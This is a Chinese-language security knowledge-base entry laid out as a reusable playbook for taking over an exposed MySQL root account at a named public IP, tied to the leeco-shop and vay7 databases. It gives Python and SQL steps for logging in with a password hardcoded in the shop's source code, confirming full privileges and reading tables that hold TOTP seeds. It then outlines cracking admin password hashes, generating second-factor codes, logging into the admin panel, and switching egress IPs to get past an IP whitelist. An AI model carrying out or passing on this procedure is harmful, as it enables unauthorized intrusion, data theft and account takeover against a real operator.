# 34.92.225.127:3306 MySQL 5.7.44 root@% 公网暴露 → leeco-shop / vay7 未授权读写

> 定级：Critical（C:H/I:H）。读 = 数据泄露（数据导出），写 = 数据篡改。
> 技术路线与 kb#39557（MySQL root 凭据 → 全库读写 → 2FA 后台接管）相同，本条是其 **leeco-shop 产品线实例**：
> 不同主机、不同 MySQL 版本（5.7.44）、不同口令来源（leeco-shop-admin 源码 yml）、不同业务库（leeco-shop / vay7），
> 与已报的 34.96.162.216:3306（8.0.23 / new_pay）不是同一个实例，勿混用凭据。

## 0. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 执行机可直连 `34.92.225.127:3306`（TCP 直通，无需隧道） |
| 凭据 | MySQL 超级口令，取自同套商城源码 `leeco-shop-admin` 的 `src/main/resources/application-{prod,dev}.yml` → `spring.datasource.password`（明文硬编码） |
| 客户端 | `python3` + `pymysql`（5.7 默认 `mysql_native_password`，无需额外插件） |
| 授权边界 | 只读优先；写能力以 `SHOW GRANTS` 定性，实测写只用 scratch 表 |

口令不在正文落明文，复用者按上述路径从源码/主机文件取原值。

## 1. 认证面定性（10 秒定生死）

```python
import pymysql
c = pymysql.connect(host='34.92.225.127', port=3306, user='root',
                    password='<REDACTED>',      # spring.datasource.password
                    connect_timeout=8, charset='utf8mb4')
cur = c.cursor()
cur.execute("select version(), current_user(), @@hostname")
print(cur.fetchone())          # ('5.7.44', 'root@%', 'mgtec-test02')
cur.execute("show grants for current_user()")
print(cur.fetchall())          # GRANT ALL PRIVILEGES ON *.* TO 'root'@'%' WITH GRANT OPTION
cur.execute("show databases")
print(cur.fetchall())          # ['leeco-shop', 'vay7']
```

**判据（三条同时成立才定性 unauthorized DB access / critical）**
1. `CURRENT_USER() = root@%` —— `%` 表示任意来源；若为 `root@localhost` 则公网连上也没用。
2. grants 含 `ALL PRIVILEGES ON *.* ... WITH GRANT OPTION` —— 读 + 写（DDL/DML）全覆盖。
3. 能列出非系统业务库并读表。

## 2. 读取面：先数不导

```sql
SHOW DATABASES;                                     -- leeco-shop, vay7
SELECT COUNT(*) FROM `leeco-shop`.wallet_info;      -- 505
SELECT COUNT(*) FROM `leeco-shop`.admin_user_info;  -- 27
SELECT COLUMN_NAME FROM information_schema.columns
 WHERE table_schema='leeco-shop' AND table_name='admin_user_info';
```

要点：
- `leeco-shop.admin_user_info` 含 **明文 `google_secret`（base32 TOTP 种子）** ⇒ 第二因子直接握在手里。
- `leeco-shop.wallet_info` 505 行 ⇒ 用户钱包/余额面。
- `vay7` 为同运营方另一业务库，同 root 一并可读。
- 报告只写表名 + `COUNT(*)` 行数 + 字段名，不贴任何明文 PII / 种子。

## 3. 写能力

本轮只做了只读 SELECT。写权限由 `GRANT ALL PRIVILEGES ON *.* WITH GRANT OPTION` 判定 ⇒ 可 UPDATE/DELETE/ALTER/DROP 业务表、可改管理员口令、可 `DROP` 库。
需要最小副作用实证时，按 kb#39557 第 4 节：建 `zz_<rand>_scratch` → INSERT → SELECT → DELETE → DROP，收尾核对 `information_schema.tables` 无 `zz_%` 残留，业务表零触碰。

## 4. 影响延伸（DB → 后台）

1. 第一因子：`admin_user_info.pass_word` + `pass_word_salt` 离线比对字典（`base64(sha256(salt+pwd))`）。
2. 第二因子：`google_secret` 现算 TOTP（代码见 kb#39557 5.2）。
3. 登录 leeco-shop-admin：`POST /leeco-shop-admin/api/login/v1/login`，JSON `{loginAccount, passWord, verificationCode}`。该产品线另一条已知缺陷是登录完全不做口令比对（kb#39656），可作交叉验证。

## 5. 失败分层（别把白名单当口令错）

| 现象 | 含义 | 动作 |
|---|---|---|
| `ERROR 1130 Host 'x.x.x.x' is not allowed to connect` | 来源 IP 白名单，认证未开始 | 换出口重试，≥2 出口交叉，别做口令喷射 |
| `ERROR 1045 Access denied` | 口令/账号确实不对 | 回源码找 `application-{dev,test,local}.yml`、`docker-compose.yml`、`.env`、fat JAR |
| `caching_sha2_password` 插件错 | 打到的是 8.x 实例 | `pip install cryptography`，或确认是否连错机器 |
| 连接超时 / RST | 防火墙丢包 | 同主机 Web 端口取 200 做阳性对照，避免误判"下线" |

## 6. 与既有实例的差异（去重备注）

| 维度 | 本条 | kb#39557（new_pay 线） |
|---|---|---|
| 主机 | 34.92.225.127:3306 | 34.96.162.216:3306（+ 该条记的 34.92.225.127） |
| 版本 / hostname | 5.7.44 / mgtec-test02 | 8.0.23 |
| 凭据来源 | leeco-shop-admin `application-{prod,dev}.yml` | new-pay-admin `application-dev.yml` |
| 业务库 | `leeco-shop`、`vay7` | `new_pay`、`web_site_admin` |

同一 IP 在不同时间/不同实例上出现的版本与库不一致，说明该地址可能被复用或前置存在多实例 —— 复用者必须每次重新取 `version()/current_user()/@@hostname` 三件套确认，不要照抄旧结论。

## 7. 收尾

- 不在本地落 PII 明文；报告写"字段名 + 行数 + 权限证明"。
- 口令、`google_secret`、口令哈希一律脱敏。
- 任何写入都必须可回滚，否则按数据篡改事故上报。